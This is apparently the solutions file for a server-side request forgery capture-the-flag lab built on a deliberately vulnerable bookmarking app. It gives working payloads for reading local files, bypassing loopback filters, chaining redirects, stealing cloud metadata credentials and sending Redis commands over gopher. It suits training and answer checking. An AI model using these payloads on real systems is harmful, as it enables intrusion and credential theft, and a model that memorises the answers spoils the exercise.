# Solutions · Server-side request forgery (Dogear)

Spoilers. Flags are random for every new container, so this file shows where each one lives and
how to reach it. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8150` · Exploit server: `http://localhost:8151`

`/health` lists the internal services: hook sender 8154, staff wiki 8155, render farm 8156,
picture store 8157, feed worker 8158, deploy API 8159, Redis 6379, the import key file and
"instance metadata v1".

| # | Challenge | Feature | Filter | Address that works | Flag in |
|---|-----------|---------|--------|--------------------|---------|
| 1 | Save a link | `/save` | none | `http://127.0.0.1:8155/` | staff wiki |
| 2 | Import bookmarks | `/import` | none, any scheme | `file:///etc/dogear/import.key` | the file |
| 3 | Reader view | `/reader` | list of names | `http://127.1:8156/` | render farm |
| 4 | Shelf picture | `/avatar` | must start with the image host | `http://cdn.dogear.test@127.0.0.1:8157/` | picture store |
| 5 | Follow a feed | `/feeds` | resolves and checks, follows redirects | a 302 on the exploit server | feed worker |
| 6 | Webhook | `/hooks` | none, blind | the exploit server | `Authorization` header |
| 7 | Image proxy | `/img?url=` | resolves, blocks loopback and private | `http://169.254.169.254/...` | instance credentials |
| 8 | Old sources | `/legacy` | names, web ports | `gopher://127.1:6379/_...` | Redis |
| 9 | Partner logo | `/partners` | exactly this site | `/out?to=` on this site | deploy API |

---

## 1 · Save a link

Save `http://127.0.0.1:8155/`. The preview is the staff wiki, break-glass code included.

## 2 · Import bookmarks

`file:///etc/passwd` proves that the importer opens local files ("No bookmarks in that file. It
starts like this: ..."). The health page names the key file: `file:///etc/dogear/import.key`.

## 3 · Reader view

`http://127.0.0.1:8156/` and `http://localhost:8156/` are refused: the host is compared with a
list of names. Any other spelling of the loopback address passes:

```
http://127.1:8156/          http://2130706433:8156/          http://0x7f000001:8156/
```

## 4 · Shelf picture

The address only has to start with `http://cdn.dogear.test`. Make that text the user name:

```
http://cdn.dogear.test@127.0.0.1:8157/
```

The answer is not a picture, and the error shows it.

## 5 · Follow a feed

Every spelling of a private address is refused, because the name is resolved before the check.
The fetcher follows redirects without checking again. On the exploit server store a page:

```
Path     /hop
Status   302
Headers  Location: http://127.0.0.1:8158/
```

Follow `http://localhost:8151/hop`. "That is not a feed. It starts like this: ..." shows the
status page of the feed worker.

## 6 · Webhook

Send the test event to `http://localhost:8151/x`. The page says "Delivered". The request in the
exploit server's log carries `Authorization: Bearer FLAG{...}`.

## 7 · Image proxy

Loopback and the private ranges are refused, redirects are not followed. The metadata address is
link-local, which is neither:

```
/img?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
dogear-imageproxy
/img?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/dogear-imageproxy
```

The flag is the `SecretAccessKey`.

## 8 · Old sources

`dict://127.0.0.1:6379/INFO` is refused by name, `dict://127.1:6379/INFO` is not. List the keys:

```
dict://127.1:6379/KEYS%20*
```

`dict://127.1:6379/GET%20dogear:mailer:password` fails with a wrong number of arguments: curl
replaces the colons of a dict command with spaces. gopher sends the bytes as written:

```
gopher://127.1:6379/_GET%20dogear%3Amailer%3Apassword%0D%0AQUIT%0D%0A
```

## 9 · Partner logo

Only `http://127.0.0.1:8150/...` is accepted, compared exactly, and redirects are followed. The
links on the shelf go through `/out?to=`, which redirects anywhere:

```
http://127.0.0.1:8150/out?to=http%3A%2F%2F127.0.0.1%3A8159%2F
```

The deploy API lists `/v1/token` and `/v1/backup/latest?token=<token>`. Ask for a token, then
for the backup within a minute:

```
http://127.0.0.1:8150/out?to=http%3A%2F%2F127.0.0.1%3A8159%2Fv1%2Ftoken
http://127.0.0.1:8150/out?to=http%3A%2F%2F127.0.0.1%3A8159%2Fv1%2Fbackup%2Flatest%3Ftoken%3DTOKEN
```

The flag is the `decryption_key`.
